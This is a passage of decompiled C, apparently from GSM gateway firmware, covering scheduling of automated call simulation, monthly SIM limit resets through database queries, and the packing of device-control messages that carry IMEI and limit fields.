  }
  if (local_c == 0) {
    local_18 = num;
  }
  else {
    iVar1 = rand();
    local_10 = strtok(num,",");
    for (local_8 = 0; local_8 < iVar1 % (local_c + 1); local_8 = local_8 + 1) {
      local_10 = strtok((char *)0x0,",");
    }
    local_18 = local_10;
  }
  return local_18;
}



/* FUNCTION get_period_setting @ 08049e4c */

void get_period_setting(char *period_setting,int *end_time_p,int *next_time_p)

{
  char cVar1;
  char *pcVar2;
  uint uVar3;
  int local_3c;
  int local_38;
  int local_34;
  int local_30;
  time_t local_2c;
  int local_28;
  char *local_24;
  int local_20;
  tm *local_1c;
  int local_18;
  tm *local_14;
  int local_10;
  
                    /* Unresolved local var: time_t now_time@[???]
                       Unresolved local var: time_t day_time@[???]
                       Unresolved local var: char * next_sch@[???]
                       Unresolved local var: int first_time@[???]
                       Unresolved local var: int start_m@[???]
                       Unresolved local var: int start_h@[???]
                       Unresolved local var: int end_m@[???]
                       Unresolved local var: int end_h@[???]
                       Unresolved local var: tm * utm@[???]
                       Unresolved local var: int u_hour@[???]
                       Unresolved local var: tm * tm@[???]
                       Unresolved local var: int time_zone@[???] */
  local_2c = time((time_t *)0x0);
  local_28 = (local_2c / 0x15180) * 0x15180;
  local_20 = -1;
  *end_time_p = -1;
  *next_time_p = -1;
  local_1c = gmtime(&local_2c);
  local_18 = local_1c->tm_hour;
  local_14 = localtime(&local_2c);
  local_10 = local_14->tm_hour - local_18;
  if (local_10 < -0xc) {
    local_10 = local_10 + 0x18;
  }
  else if (0xc < local_10) {
    local_10 = local_10 + -0x18;
  }
  local_28 = ((local_10 * 0xe10 + local_2c) / 0x15180) * 0x15180;
  dlog(0,"get_period_setting","auto_dial.c",0x7f,"time_zone:%d\n",local_10);
  do {
    pcVar2 = strchr(period_setting,0x7c);
    if ((pcVar2 == (char *)0x0) && (local_24 = (char *)0x0, *period_setting == '\0'))
    goto LAB_0804a185;
    if (pcVar2 == (char *)0x0) {
      uVar3 = 0xffffffff;
      pcVar2 = period_setting;
      do {
        if (uVar3 == 0) break;
        uVar3 = uVar3 - 1;
        cVar1 = *pcVar2;
        pcVar2 = pcVar2 + 1;
      } while (cVar1 != '\0');
      local_24 = period_setting + (~uVar3 - 1);
    }
    else {
      *pcVar2 = '\0';
      local_24 = pcVar2 + 1;
    }
    sscanf(period_setting,"%d:%d-%d:%d",&local_34,&local_30,&local_3c,&local_38);
    dlog(0,"get_period_setting","auto_dial.c",0x84,"%d:%d-%d:%d\n",local_34,local_30,local_3c,
         local_38);
    if (local_20 == -1) {
      local_20 = local_30 * 0x3c + local_34 * 0xe10 + local_28 + 0x15180 + local_10 * -0xe10;
    }
    if (0 < *end_time_p) {
      *next_time_p = local_30 * 0x3c + local_34 * 0xe10 + local_28 + local_10 * -0xe10;
LAB_0804a185:
      if (*next_time_p == -1) {
        *next_time_p = local_20;
      }
      if (0 < *end_time_p) {
        *end_time_p = (*end_time_p - local_2c) / 0x3c;
      }
      dlog(0,"get_period_setting","auto_dial.c",0x93,"end time:%d",*end_time_p);
      return;
    }
    if ((local_30 * 0x3c + local_34 * 0xe10 + local_28 <= local_10 * 0xe10 + local_2c) &&
       (local_10 * 0xe10 + local_2c < local_38 * 0x3c + local_3c * 0xe10 + local_28)) {
      *end_time_p = local_38 * 0x3c + local_3c * 0xe10 + local_28 + local_10 * -0xe10;
      printf("end %d-%d\n",local_3c,local_38);
    }
    period_setting = local_24;
  } while( true );
}



/* FUNCTION start_mode @ 0804a208 */

void start_mode(human_mode *mode)

{
  int iVar1;
  char *__src;
  byte *pbVar2;
  byte *pbVar3;
  bool bVar4;
  bool bVar5;
  uint32_t local_3444;
  char local_3440 [4096];
  int local_2440;
  int local_243c;
  char local_2438 [4096];
  char local_1438 [4096];
  char local_438 [1024];
  DB_RES *local_38;
  DB_ROW local_34;
  int *local_30;
  uint local_2c;
  int local_28;
  int local_24;
  int local_20;
  int local_1c;
  undefined4 local_18;
  int local_14;
  
                    /* Unresolved local var: DB_RES * res@[???]
                       Unresolved local var: DB_ROW row@[???]
                       Unresolved local var: human_line * human_line@[???]
                       Unresolved local var: char[1024] sql@[???]
                       Unresolved local var: char[4096] num@[???]
                       Unresolved local var: char[4096] num2@[???]
                       Unresolved local var: int now_time@[???]
                       Unresolved local var: int rand_time@[???]
                       Unresolved local var: int period_min@[???]
                       Unresolved local var: int period_max@[???]
                       Unresolved local var: int talk_time_min@[???]
                       Unresolved local var: int talk_time_max@[???]
                       Unresolved local var: int idle@[???]
                       Unresolved local var: int next_start@[???]
                       Unresolved local var: int period_type@[???] */
  memset(local_1438,0,0x1000);
  memset(local_2438,0,0x1000);
  local_2c = time((time_t *)0x0);
  local_24 = 0;
  local_243c = 0;
  local_18 = 0;
  local_14 = 0;
  srand(local_2c);
  sprintf(local_438,
          "select dial_num,period_min,period_max,talk_time_min,talk_time_max,period_type,period_setting from auto_simulation where id=\'%d\'"
          ,mode->id);
  local_38 = db_query_store_result(local_438);
  local_34 = db_fetch_row(local_38);
  if (local_34 != (DB_ROW)0x0) {
    strncpy(local_2438,*local_34,0xfff);
    local_14 = atoi(local_34[5]);
    if (local_14 == 1) {
                    /* Unresolved local var: char[4096] period_setting@[???] */
      strncpy(local_3440,local_34[6],0xfff);
      get_period_setting(local_3440,&local_243c,&local_2440);
    }
    else {
      local_24 = atoi(local_34[1]);
      local_243c = atoi(local_34[2]);
    }
    local_20 = atoi(local_34[3]);
    local_1c = atoi(local_34[4]);
    db_free_result(local_38);
    local_38 = (DB_RES *)0x0;
    if ((local_14 != 1) || (0 < local_243c)) {
      sprintf(local_438,
              "select line_name,call_state,gsm_status from device_line where id in (select line_id from human_ref where auto_simulation_id=\'%d\')"
              ,mode->id);
      local_38 = db_query_store_result(local_438);
      checkpoint(0,"start_mode","auto_dial.c",0xb9);
      while (local_34 = db_fetch_row(local_38), local_34 != (DB_ROW)0x0) {
        checkpoint(0,"start_mode","auto_dial.c",0xbb);
        local_30 = malloc(0x38);
        if (local_30 == (int *)0x0) break;
        checkpoint(0,"start_mode","auto_dial.c",0xbf);
        if (local_243c == local_24) {
          local_28 = 1;
        }
        else {
          local_28 = rand();
          local_28 = local_28 % ((local_243c - local_24) * 0x3c);
        }
        checkpoint(0,"start_mode","auto_dial.c",0xc3);
        iVar1 = _create_timer(local_28 * 1000,local_30,human_line_timeout,"human_line_timeout");
        local_30[0xd] = iVar1;
        start_timer(local_30[0xd],1);
        iVar1 = atoi(*local_34);
        *local_30 = iVar1;
        if (local_1c == local_20) {
          local_30[9] = local_20;
        }
        else {
          iVar1 = rand();
          local_30[9] = iVar1 % (local_1c - local_20) + local_20;
        }
        iVar1 = rand();
        local_30[10] = iVar1;
        local_30[0xc] = 0;
        strncpy(local_1438,local_2438,0xfff);
        dlog(0,"start_mode","auto_dial.c",0xcc,"num:%s",local_1438);
        __src = rand_num(local_1438);
        strncpy((char *)(local_30 + 1),__src,0x20);
        bVar4 = (DB_ROW)0xfffffff7 < local_34;
        bVar5 = local_34 + 2 == (DB_ROW)0x0;
        iVar1 = 3;
        pbVar2 = (byte *)local_34[2];
        pbVar3 = &DAT_0805b184;
        do {
          if (iVar1 == 0) break;
          iVar1 = iVar1 + -1;
          bVar4 = *pbVar2 < *pbVar3;
          bVar5 = *pbVar2 == *pbVar3;
          pbVar2 = pbVar2 + 1;
          pbVar3 = pbVar3 + 1;
        } while (bVar5);
        if ((!bVar4 && !bVar5) == bVar4) {
          if (*local_34[1] != '\0') {
            bVar4 = (DB_ROW)0xfffffffb < local_34;
            bVar5 = local_34 + 1 == (DB_ROW)0x0;
            iVar1 = 0xb;
            pbVar2 = (byte *)local_34[1];
            pbVar3 = (byte *)"CHANGE LINE";
            do {
              if (iVar1 == 0) break;
              iVar1 = iVar1 + -1;
              bVar4 = *pbVar2 < *pbVar3;
              bVar5 = *pbVar2 == *pbVar3;
              pbVar2 = pbVar2 + 1;
              pbVar3 = pbVar3 + 1;
            } while (bVar5);
            if ((!bVar4 && !bVar5) != bVar4) {
              bVar4 = (DB_ROW)0xfffffffb < local_34;
              bVar5 = local_34 + 1 == (DB_ROW)0x0;
              iVar1 = 10;
              pbVar2 = (byte *)local_34[1];
              pbVar3 = (byte *)"CLINE FAIL";
              do {
                if (iVar1 == 0) break;
                iVar1 = iVar1 + -1;
                bVar4 = *pbVar2 < *pbVar3;
                bVar5 = *pbVar2 == *pbVar3;
                pbVar2 = pbVar2 + 1;
                pbVar3 = pbVar3 + 1;
              } while (bVar5);
              if ((!bVar4 && !bVar5) != bVar4) {
                bVar4 = (DB_ROW)0xfffffffb < local_34;
                bVar5 = local_34 + 1 == (DB_ROW)0x0;
                iVar1 = 4;
                pbVar2 = (byte *)local_34[1];
                pbVar3 = &DAT_0805b187;
                do {
                  if (iVar1 == 0) break;
                  iVar1 = iVar1 + -1;
                  bVar4 = *pbVar2 < *pbVar3;
                  bVar5 = *pbVar2 == *pbVar3;
                  pbVar2 = pbVar2 + 1;
                  pbVar3 = pbVar3 + 1;
                } while (bVar5);
                if ((!bVar4 && !bVar5) != bVar4) goto LAB_0804a75e;
              }
            }
          }
          local_30[0xb] = 1;
        }
        else {
LAB_0804a75e:
          local_30[0xb] = 0;
        }
        WriteToLog("start_mode","auto_dial.c",0xd0,
                   "insert human line id:%d, idle:%d, time:%d, talk:%d, num:%s",*local_30,
                   local_30[0xb],local_28,local_30[9],local_30 + 1);
        delete_human_line_by_name(*local_30);
        datalist_append(human.line_list,local_30);
      }
    }
    stop_timer(mode->timer);
    checkpoint(0,"start_mode","auto_dial.c",0xd6);
    dlog(0,"start_mode","auto_dial.c",0xd8,"%d, %d",local_243c,local_24);
    local_28 = local_24 * 0x3c;
    checkpoint(0,"start_mode","auto_dial.c",0xdc);
    if (local_14 == 1) {
      sprintf(local_438,
              "update auto_simulation set last_time=now(), next_time=from_unixtime(%d) where id=\'%d\'"
              ,local_2440,mode->id);
    }
    else {
      sprintf(local_438,
              "update auto_simulation set last_time=now(), next_time=from_unixtime(%d) where id=\'%d\'"
              ,local_28 + local_2c,mode->id);
    }
    if (local_38 != (DB_RES *)0x0) {
      db_free_result(local_38);
    }
    db_query(local_438);
    sprintf(local_438,"insert into logs set log=\'Behavior(%s) start %d min\'",mode->name,
            local_243c - local_24);
    db_query(local_438);
    iVar1 = local_28;
    if (local_14 == 1) {
      iVar1 = local_2440 - local_2c;
    }
    local_3444 = iVar1 * 1000;
    set_timer_interval(mode->timer,local_3444);
    start_timer(mode->timer,1);
  }
  return;
}



/* FUNCTION set_timer_interval @ 0804a9b4 */

void set_timer_interval(timer *timer,uint32_t interval)

{
  timer->interval = interval;
  return;
}



/* FUNCTION delete_human_mode @ 0804a9c1 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void delete_human_mode(void)

{
  int iVar1;
  int local_c;
  
                    /* Unresolved local var: datalist_iterator * it@[???] */
  for (local_c = datalist_first(human.mode_list); local_c != 0; local_c = datalist_next(local_c)) {
                    /* Unresolved local var: human_mode * m@[???] */
    iVar1 = datalist_itdata(local_c);
    destroy_timer(*(undefined4 *)(iVar1 + 0x24));
  }
  datalist_free(human.mode_list);
  human.mode_list = (datalist *)create_datalist();
  datalist_init(human.mode_list);
  return;
}



/* FUNCTION human_check @ 0804aa2f */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void human_check(void)

{
  int iVar1;
  char local_424 [1024];
  DB_RES *local_24;
  DB_ROW local_20;
  time_t local_1c;
  int local_18;
  int local_14;
  undefined4 local_10;
  undefined4 local_c;
  int *local_8;
  
                    /* Unresolved local var: DB_RES * res@[???]
                       Unresolved local var: DB_ROW row@[???]
                       Unresolved local var: int now_time@[???]
                       Unresolved local var: int id@[???]
                       Unresolved local var: int next_time@[???]
                       Unresolved local var: int period_type@[???]
                       Unresolved local var: int period_max@[???]
                       Unresolved local var: char[1024] sql@[???]
                       Unresolved local var: char[4096] period_setting@[???]
                       Unresolved local var: human_mode * mode@[???] */
  local_1c = time((time_t *)0x0);
  local_10 = 0;
  local_c = 0;
  checkpoint(0,"human_check","auto_dial.c",0x100);
  delete_human_mode();
  memcpy(local_424,
         "select id, UNIX_TIMESTAMP(next_time),name,period_type,period_max,period_setting from auto_simulation where disable!=\'1\'"
         ,0x78);
  local_24 = db_query_store_result(local_424);
  while( true ) {
    local_20 = db_fetch_row(local_24);
    if (local_20 == (DB_ROW)0x0) break;
    local_18 = atoi(*local_20);
    local_14 = atoi(local_20[1]);
    local_14 = local_14 - local_1c;
    if (local_14 < 5) {
      local_14 = 5;
    }
    local_8 = malloc(0x28);
    if (local_8 == (int *)0x0) break;
    iVar1 = _create_timer(local_14 * 1000,local_8,start_mode,"start_mode");
    local_8[9] = iVar1;
    start_timer(local_8[9],1);
    *local_8 = local_18;
    strncpy((char *)(local_8 + 1),local_20[2],0x1f);
    datalist_append(human.mode_list,local_8);
    dlog(0,"human_check","auto_dial.c",0x115,"add auto dial plan , id=%d, next_time=%d",local_18,
         local_14);
  }
  if (local_24 != (DB_RES *)0x0) {
    mysql_free_result(local_24);
  }
  checkpoint(0,"human_check","auto_dial.c",0x118);
  return;
}



/* FUNCTION human_init @ 0804ac12 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void human_init(void)

{
  checkpoint(0,"human_init","auto_dial.c",0x11d);
  human.mode_list = (datalist *)create_datalist();
  datalist_init(human.mode_list);
  human.line_list = (datalist *)create_datalist();
  datalist_init(human.line_list);
  return;
}



/* FUNCTION month_reset_check @ 0804ac6c */

void month_reset_check(xchanged *xchanged)

{
  DB_RES *pDVar1;
  int iVar2;
  DB_ROW ppcVar3;
  int local_14;
  
                    /* Unresolved local var: int next_time@[???]
                       Unresolved local var: DB_RES * res@[???]
                       Unresolved local var: DB_ROW row@[???] */
  local_14 = 0x15180;
  pDVar1 = db_query_store_result
                     (
                     "select sim_name from sim  where month_limit_time>0 and if(`month_last_reset_time`<if(day(curdate())< (`month_reset_day`), date_add(date_add(curdate(), interval - day(curdate()) + (`month_reset_day`) day), interval - 1 month), date_add(curdate(), interval - day(curdate()) +(`month_reset_day`) day)), 1, 0) "
                     );
  while( true ) {
    ppcVar3 = db_fetch_row(pDVar1);
    if (ppcVar3 == (DB_ROW)0x0) break;
                    /* Unresolved local var: int sim_name@[???] */
    iVar2 = atoi(*ppcVar3);
    db_query("insert into logs set sim_name=\'%d\', log=\'auto reset month remain\'",iVar2);
  }
  db_free_result(pDVar1);
  db_query(
          "update sim set month_remain_time=if(month_limit_time=-1, -1, month_limit_time*60), month_last_reset_time=now() where month_limit_time>0 and if(`month_last_reset_time`<if(day(curdate())< (`month_reset_day`), date_add(date_add(curdate(), interval - day(curdate()) + (`month_reset_day`) day), interval - 1 month), date_add(curdate(), interval - day(curdate()) +(`month_reset_day`) day)), 1, 0) "
          );
  pDVar1 = db_query_store_result("SELECT 86410-UNIX_TIMESTAMP(NOW())+UNIX_TIMESTAMP(DATE(NOW()))");
  if (pDVar1 != (DB_RES *)0x0) {
    ppcVar3 = db_fetch_row(pDVar1);
    if (ppcVar3 != (DB_ROW)0x0) {
      local_14 = atoi(*ppcVar3);
      db_free_result(pDVar1);
    }
  }
  dlog(0,"month_reset_check","auto_reset_remain.c",0x1f,"month next time:%d",local_14);
  if (month_limit_timer == (timer *)0x0) {
    month_limit_timer =
         (timer *)_create_timer(local_14 * 1000,xchanged,month_reset_check,"month_reset_check");
  }
  else {
    pDVar1 = db_query_store_result
                       (
                       "select 4 as type,sim_name,dev_disable,month_remain_time from sim where day(month_last_reset_time)=day(curdate())"
                       );
    if (pDVar1 != (DB_RES *)0x0) {
      ppcVar3 = db_fetch_row(pDVar1);
      if (ppcVar3 != (DB_ROW)0x0) {
        sendto_from_row(xchanged,ppcVar3);
        db_free_result(pDVar1);
      }
    }
    set_timer_interval(month_limit_timer,local_14 * 1000);
  }
  start_timer(month_limit_timer,1);
  return;
}



/* FUNCTION set_timer_interval @ 0804ae01 */

void set_timer_interval(timer *timer,uint32_t interval)

{
  timer->interval = interval;
  return;
}



/* FUNCTION find_auto_reset @ 0804ae0e */

auto_reset_remain * find_auto_reset(int s_id,auto_reset_remain **prev)

{
  auto_reset_remain *local_18;
  
                    /* Unresolved local var: auto_reset_remain * tmp@[???] */
  *prev = auto_reset_remain_head;
  if (auto_reset_remain_head == (auto_reset_remain *)0x0) {
    local_18 = *prev;
  }
  else if ((*prev)->s_id == s_id) {
    local_18 = *prev;
  }
  else {
    while (*prev != (auto_reset_remain *)0x0) {
      if ((*prev)->next == (auto_reset_remain *)0x0) {
        return (auto_reset_remain *)0x0;
      }
      if ((*prev)->next->s_id == s_id) {
        return (*prev)->next;
      }
      *prev = (*prev)->next;
    }
    local_18 = (auto_reset_remain *)0x0;
  }
  return local_18;
}



/* FUNCTION del_auto_reset_remain @ 0804aea3 */

void del_auto_reset_remain(int s_id)

{
  auto_reset_remain *local_c;
  auto_reset_remain *local_8;
  
                    /* Unresolved local var: auto_reset_remain * prev@[???]
                       Unresolved local var: auto_reset_remain * tmp@[???] */
  local_8 = find_auto_reset(s_id,&local_c);
  if (local_8 != (auto_reset_remain *)0x0) {
    if (local_8 == auto_reset_remain_head) {
      auto_reset_remain_head = local_8->next;
    }
    else {
      local_c->next = local_8->next;
    }
    destroy_timer(local_8->reset_timer);
    free(local_8);
  }
  return;
}



/* FUNCTION do_auto_reset_remain @ 0804af02 */

void do_auto_reset_remain(auto_reset_remain *auto_reset)

{
  reset_call_time_limit(auto_reset->xchanged,auto_reset->s_id);
  reset_call_count_limit(auto_reset->xchanged,auto_reset->s_id);
  reset_sms_limit(auto_reset->xchanged,auto_reset->s_id);
  del_auto_reset_remain(auto_reset->s_id);
  return;
}



/* FUNCTION add_auto_reset_remain @ 0804af5c */

void add_auto_reset_remain(xchanged *xchanged,int s_id)

{
  auto_reset_remain *paVar1;
  timer *ptVar2;
  char local_41c [1024];
  auto_reset_remain *local_1c;
  DB_RES *local_18;
  DB_ROW local_14;
  int local_10;
  int local_c;
  
                    /* Unresolved local var: DB_RES * res@[???]
                       Unresolved local var: DB_ROW row@[???]
                       Unresolved local var: int sleep_time@[???]
                       Unresolved local var: int auto_reset_flag@[???]
                       Unresolved local var: auto_reset_remain * tmp@[???]
                       Unresolved local var: char[1024] sql@[???] */
  sprintf(local_41c,"select auto_reset_remain,auto_reset_remain_s from sim where sim_name=\'%d\'",
          s_id);
  local_18 = db_query_store_result(local_41c);
  local_14 = db_fetch_row(local_18);
  if (local_14 != (DB_ROW)0x0) {
    local_c = atoi(*local_14);
    local_10 = atoi(local_14[1]);
  }
  if (local_18 != (DB_RES *)0x0) {
    mysql_free_result(local_18);
    if (local_c != 0) {
      if (local_10 == 0) {
        reset_call_time_limit(xchanged,s_id);
        reset_call_count_limit(xchanged,s_id);
        reset_sms_limit(xchanged,s_id);
      }
      paVar1 = find_auto_reset(s_id,&local_1c);
      if (paVar1 == (auto_reset_remain *)0x0) {
        paVar1 = malloc(0x10);
        paVar1->s_id = s_id;
        paVar1->xchanged = xchanged;
        local_1c = paVar1;
        ptVar2 = (timer *)_create_timer(local_10 * 1000,paVar1,do_auto_reset_remain,
                                        "do_auto_reset_remain");
        paVar1->reset_timer = ptVar2;
        start_timer(local_1c->reset_timer,1);
        local_1c->next = auto_reset_remain_head;
        auto_reset_remain_head = local_1c;
        sprintf(local_41c,
                "insert into logs set sim_name=\'%d\', log=\'SIM will reset remain after %d seconds\'"
                ,s_id,local_10);
        db_query(local_41c);
      }
    }
  }
  return;
}



/* FUNCTION sendto_cli @ 0804b0f4 */

void sendto_cli(xchanged *xchanged)

{
  ssize_t sVar1;
  
  dlog(0,"sendto_cli","bottom.c",0x1e,"sendlen:%d",xchanged->sendlen);
  sVar1 = sendto(xchanged->sock,xchanged->sendbuf,xchanged->sendlen,0x40,
                 (sockaddr *)&xchanged->cli_addr,xchanged->cli_addr_len);
  if (sVar1 < 0) {
    WriteToLog("sendto_cli","bottom.c",0x21,"sendto error:%m");
  }
  stop_timer(xchanged->resend_timer);
  start_timer(xchanged->resend_timer,1);
  return;
}



/* FUNCTION ka_timeout @ 0804b1cc */

void ka_timeout(xchanged *xchanged)

{
  xchanged->bottom_alive = 0;
  db_query("update system set bottom_alive=0 ");
  machine_data_init();
  xchanged->init_step = 0;
  return;
}



/* FUNCTION recheck_init @ 0804b1f9 */

void recheck_init(xchanged *xchanged)

{
  checkpoint(0,"recheck_init","bottom.c",0x32);
  xchanged->bottom_alive = 0;
  if (xchanged->bottom_alive == 0) {
    xchanged->init_step = 0;
    if (xchanged->res != (DB_RES *)0x0) {
      db_free_result(xchanged->res);
      xchanged->res = (DB_RES *)0x0;
    }
    sendto_init(xchanged);
  }
  return;
}



/* FUNCTION sendto_from_row @ 0804b270 */

void sendto_from_row(xchanged *xchanged,DB_ROW row)

{
  char cVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  uint uVar5;
  int iVar6;
  int iVar7;
  int iVar8;
  int iVar9;
  int iVar10;
  uint uVar11;
  byte *pbVar12;
  char *pcVar13;
  byte *pbVar14;
  char *pcVar15;
  bool bVar16;
  bool bVar17;
  bool bVar18;
  char local_85f;
  char local_85e;
  char local_85d;
  int local_30;
  int local_2c;
  char local_22;
  char local_21;
  char *local_14;
  int local_10;
  
                    /* Unresolved local var: uint32_t checksum@[???]
                       Unresolved local var: uint32_t id@[???]
                       Unresolved local var: uchar action@[???]
                       Unresolved local var: uchar imei_mode@[???]
                       Unresolved local var: uint16_t gid@[???]
                       Unresolved local var: uint16_t aid@[???]
                       Unresolved local var: int remain_time@[???]
                       Unresolved local var: int time_unit@[???]
                       Unresolved local var: int remain_sms@[???]
                       Unresolved local var: uchar type@[???] */
  iVar2 = atoi(*row);
  cVar1 = (char)iVar2;
  checkpoint(0,"sendto_from_row","bottom.c",0x49);
  if (cVar1 == '\x01') {
                    /* Unresolved local var: char no_ring_limit@[???]
                       Unresolved local var: char no_answer_limit@[???]
                       Unresolved local var: char short_call_limit@[???]
                       Unresolved local var: char short_time@[???] */
    iVar2 = atoi(row[1]);
    iVar3 = atoi(row[2]);
    iVar4 = atoi(row[4]);
    uVar5 = atoi(row[8]);
    local_22 = (char)uVar5;
    iVar6 = atoi(row[9]);
    iVar7 = atoi(row[10]);
    iVar8 = atoi(row[0xb]);
    iVar9 = atoi(row[0xc]);
    iVar10 = atoi(row[0xf]);
    dlog(0,"sendto_from_row","bottom.c",0x56,"imei mode:%d, %s",uVar5 & 0xff,row[8]);
    if (row[6] == (char *)0x0) {
      local_2c = -1;
    }
    else {
      local_2c = atoi(row[6]);
    }
    if (row[7] == (char *)0x0) {
      local_30 = 1;
    }
    else {
      local_30 = atoi(row[7]);
    }
    builtin_strncpy(xchanged->sendbuf,"4\x12xV",4);
    xchanged->sendbuf[4] = '\x01';
    *(int *)(xchanged->sendbuf + 8) = iVar2;
    *(short *)(xchanged->sendbuf + 0xc) = (short)iVar3;
    *(short *)(xchanged->sendbuf + 0xe) = (short)iVar4;
    xchanged->sendbuf[0x10] = '\x01';
    if (local_22 == '\x04') {
      local_22 = '\x02';
    }
    xchanged->sendbuf[0x12] = local_22;
    if (row[5] == (char *)0x0) {
      builtin_strncpy(xchanged->sendbuf + 0x14,"0000",4);
      builtin_strncpy(xchanged->sendbuf + 0x18,"0000",4);
      builtin_strncpy(xchanged->sendbuf + 0x1c,"0000",4);
      xchanged->sendbuf[0x20] = '0';
      xchanged->sendbuf[0x21] = '0';
      xchanged->sendbuf[0x22] = '0';
      printf("imei:%015s \n",row[5]);
    }
    else {
      snprintf(xchanged->sendbuf + 0x14,0x10,"%015s",row[5]);
      printf("imei:%015s \n",row[5]);
    }
    *(int *)(xchanged->sendbuf + 0x24) = local_2c;
    *(int *)(xchanged->sendbuf + 0x28) = local_30;
    xchanged->sendbuf[0x2c] = (char)iVar6;
    xchanged->sendbuf[0x2d] = (char)iVar7;
    xchanged->sendbuf[0x2e] = (char)iVar8;
    xchanged->sendbuf[0x2f] = (char)iVar9;
    *(int *)(xchanged->sendbuf + 0x30) = iVar10;
    if (iVar10 != -1) {
      dlog(0,"sendto_from_row","bottom.c",0x77,"remain_sms:%d",iVar10);
    }
    uVar5 = 0xffffffff;
    pcVar13 = row[3];
    do {
      if (uVar5 == 0) break;
      uVar5 = uVar5 - 1;
      cVar1 = *pcVar13;
      pcVar13 = pcVar13 + 1;
    } while (cVar1 != '\0');
    xchanged->sendlen = ~uVar5 - 1;
    pcVar13 = row[3];
    pcVar15 = xchanged->sendbuf + 0x34;
    for (iVar3 = xchanged->sendlen; iVar3 != 0; iVar3 = iVar3 + -1) {
      *pcVar15 = *pcVar13;
      pcVar13 = pcVar13 + 1;
      pcVar15 = pcVar15 + 1;
    }
    xchanged->sendlen = xchanged->sendlen + 0x34;
    if (local_22 == '\x03') {
      sendto_cli(xchanged);
      builtin_strncpy(xchanged->sendbuf,"4\x12xV",4);
      xchanged->sendbuf[4] = 'K';
      *(int *)(xchanged->sendbuf + 8) = iVar2;
      if (row[0xe] == (char *)0x0) {
        builtin_strncpy(xchanged->sendbuf + 9,"0000",4);
        builtin_strncpy(xchanged->sendbuf + 0xd,"0000",4);
        builtin_strncpy(xchanged->sendbuf + 0x11,"0000",4);
        xchanged->sendbuf[0x15] = '0';
        xchanged->sendbuf[0x16] = '0';
        xchanged->sendbuf[0x17] = '0';
        printf("imsi imei:%015s \n",row[0xe]);
      }
      else {
        snprintf(xchanged->sendbuf + 9,0x10,"%015s",row[0xe]);
        printf("imsi imei:%015s \n",row[0xe]);
      }
      uVar5 = 0xffffffff;
      pcVar13 = row[0xd];
      do {
        if (uVar5 == 0) break;
        uVar5 = uVar5 - 1;
        cVar1 = *pcVar13;
        pcVar13 = pcVar13 + 1;
      } while (cVar1 != '\0');
      xchanged->sendlen = ~uVar5 - 1;
      pcVar13 = row[0xd];
      pcVar15 = xchanged->sendbuf + 0x1c;
      for (iVar2 = xchanged->sendlen; iVar2 != 0; iVar2 = iVar2 + -1) {
        *pcVar15 = *pcVar13;
        pcVar13 = pcVar13 + 1;
        pcVar15 = pcVar15 + 1;
      }
      xchanged->sendlen = xchanged->sendlen + 0x1c;
    }
  }
  else if (cVar1 == '\x02') {
                    /* Unresolved local var: char no_ring_limit@[???]
                       Unresolved local var: char no_answer_limit@[???]
                       Unresolved local var: char short_call_limit@[???]
                       Unresolved local var: char short_time@[???] */
    iVar2 = atoi(row[1]);
    iVar3 = atoi(row[2]);
    iVar4 = atoi(row[4]);
    builtin_strncpy(xchanged->sendbuf,"4\x12xV",4);
    xchanged->sendbuf[4] = '\x01';
    *(int *)(xchanged->sendbuf + 8) = iVar2;
    *(short *)(xchanged->sendbuf + 0xc) = (short)iVar3;
    *(short *)(xchanged->sendbuf + 0xe) = (short)iVar4;
    xchanged->sendbuf[0x10] = '\x02';
    xchanged->sendbuf[0x12] = '\0';
    builtin_strncpy(xchanged->sendbuf + 0x14,"0000",4);
    builtin_strncpy(xchanged->sendbuf + 0x18,"0000",4);
    builtin_strncpy(xchanged->sendbuf + 0x1c,"0000",4);
    xchanged->sendbuf[0x20] = '0';
    xchanged->sendbuf[0x21] = '0';
    xchanged->sendbuf[0x22] = '0';
    xchanged->sendbuf[0x24] = -1;
    xchanged->sendbuf[0x25] = -1;
    xchanged->sendbuf[0x26] = -1;
    xchanged->sendbuf[0x27] = -1;
    xchanged->sendbuf[0x28] = '\0';
    xchanged->sendbuf[0x29] = '\0';
    xchanged->sendbuf[0x2a] = '\0';
    xchanged->sendbuf[0x2b] = '\0';
    xchanged->sendbuf[0x2c] = -1;
    xchanged->sendbuf[0x2d] = -1;
    xchanged->sendbuf[0x2e] = -1;
    xchanged->sendbuf[0x2f] = -1;
    xchanged->sendbuf[0x30] = -1;
    xchanged->sendbuf[0x31] = -1;
    xchanged->sendbuf[0x32] = -1;
    xchanged->sendbuf[0x33] = -1;
    uVar5 = 0xffffffff;
    pcVar13 = row[3];
    do {
      if (uVar5 == 0) break;
      uVar5 = uVar5 - 1;
      cVar1 = *pcVar13;
      pcVar13 = pcVar13 + 1;
    } while (cVar1 != '\0');
    xchanged->sendlen = ~uVar5 - 1;
    pcVar13 = row[3];
    pcVar15 = xchanged->sendbuf + 0x34;
    for (iVar2 = xchanged->sendlen; iVar2 != 0; iVar2 = iVar2 + -1) {
      *pcVar15 = *pcVar13;
      pcVar13 = pcVar13 + 1;
      pcVar15 = pcVar15 + 1;
    }
    xchanged->sendlen = xchanged->sendlen + 0x34;
  }
  else if ((cVar1 == '\x04') || (cVar1 == '\x05')) {
                    /* Unresolved local var: uchar dev_type@[???]
                       Unresolved local var: int month_remain_time@[???] */
    if (cVar1 == '\x04') {
      local_85f = '\x01';
    }
    else {
      local_85f = '\x02';
    }
    iVar2 = atoi(row[3]);
    iVar3 = atoi(row[2]);
    if (iVar3 == 0) {
      local_85e = '(';
    }
    else {
      local_85e = ')';
    }
    local_21 = local_85e;
    iVar3 = atoi(row[1]);
    dlog(0,"sendto_from_row","bottom.c",0xb2,"id:%d\n",iVar3);
    if (((cVar1 == '\x04') && (local_85e == '(')) && (iVar2 == 0)) {
      local_21 = ')';
    }
    builtin_strncpy(xchanged->sendbuf,"4\x12xV",4);
    xchanged->sendbuf[4] = local_21;
    *(int *)(xchanged->sendbuf + 8) = iVar3;
    xchanged->sendbuf[0xc] = local_85f;
    xchanged->sendlen = 0xd;
  }
  else if (cVar1 == 'h') {
                    /* Unresolved local var: uchar dev_type@[???] */
    iVar2 = atoi(row[2]);
    if (iVar2 == 0) {
      local_85d = '(';
    }
    else {
      local_85d = ')';
    }
    iVar2 = atoi(row[1]);
    dlog(0,"sendto_from_row","bottom.c",0xbf,"SIM_LOGOUT_DISABLE id:%d\n",iVar2);
